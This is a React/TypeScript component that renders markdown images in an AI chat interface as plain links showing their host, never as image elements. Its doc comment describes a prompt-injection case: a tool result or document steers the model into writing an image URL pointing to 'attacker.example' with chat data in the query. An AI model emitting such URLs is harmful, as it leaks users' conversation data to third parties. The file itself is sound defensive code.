import { ImageIcon } from "lucide-react";
import { type ComponentPropsWithoutRef, memo, useContext } from "react";

import { InsideMarkdownLinkContext } from "@/elements/contexts/InsideMarkdownLinkContext";
import { cn } from "@/lib/utils";

const IMAGE_LINK_CLASS =
  "aui-md-img inline-flex items-baseline gap-1 font-medium text-primary underline underline-offset-4";

// Resolve against the page, as the browser does when the link is clicked, so a
// network-path URL (`//host/x.png`) still shows the host it opens. Returns
// null when the browser could not open the URL at all.
function parseHref(href: string): URL | null {
  const base = typeof document === "undefined" ? undefined : document.baseURI;
  // `new URL` in try/catch, not `URL.canParse`: the build targets Safari 16.4,
  // which lacks `URL.canParse`.
  try {
    return new URL(href, base);
  } catch {
    return null;
  }
}

/**
 * Image renderer shared by `<MarkdownText />` (live stream) and `<Markdown />`
 * (static viewers). It never renders an image element: chat markdown comes
 * from the model, and a tool result or document can steer the model into
 * writing `![](https://attacker.example/?d=<chat data>)`. An image element
 * would make the viewer's browser send that URL as soon as the message
 * renders, with no click. The image shows as a link instead, with its host,
 * so the viewer decides whether to open it.
 */
export const MarkdownImage = memo(function MarkdownImage({
  src,
  alt,
  className,
}: ComponentPropsWithoutRef<"img"> & { node?: unknown }) {
  const insideLink = useContext(InsideMarkdownLinkContext);
  const label = alt?.trim() || "Image";
  const href = typeof src === "string" ? src.trim() : "";

  // The URL transform blanks an unsafe scheme (`javascript:`, `data:`), and a
  // malformed URL cannot be opened, so there is nothing to open: show the alt
  // text only.
  const url = href ? parseHref(href) : null;
  if (!url) {
    return <span className={className}>{label}</span>;
  }

  const icon = (
    <ImageIcon aria-hidden className="size-3.5 shrink-0 self-center" />
  );

  // A linked image (`[![alt](src)](href)`) already sits in the markdown link:
  // keep that link's destination, never nest a second anchor, and leave out
  // the image host, which is not where the click goes.
  if (insideLink) {
    return (
      <span className={cn(IMAGE_LINK_CLASS, className)}>
        {icon}
        <span>{label}</span>
      </span>
    );
  }

  return (
    <a
      className={cn(IMAGE_LINK_CLASS, className)}
      href={href}
      target="_blank"
      rel="noopener noreferrer"
      title={href}
    >
      {icon}
      <span>{label}</span>
      {url.host && (
        <span className="font-normal text-muted-foreground no-underline">
          ({url.host})
        </span>
      )}
    </a>
  );
});
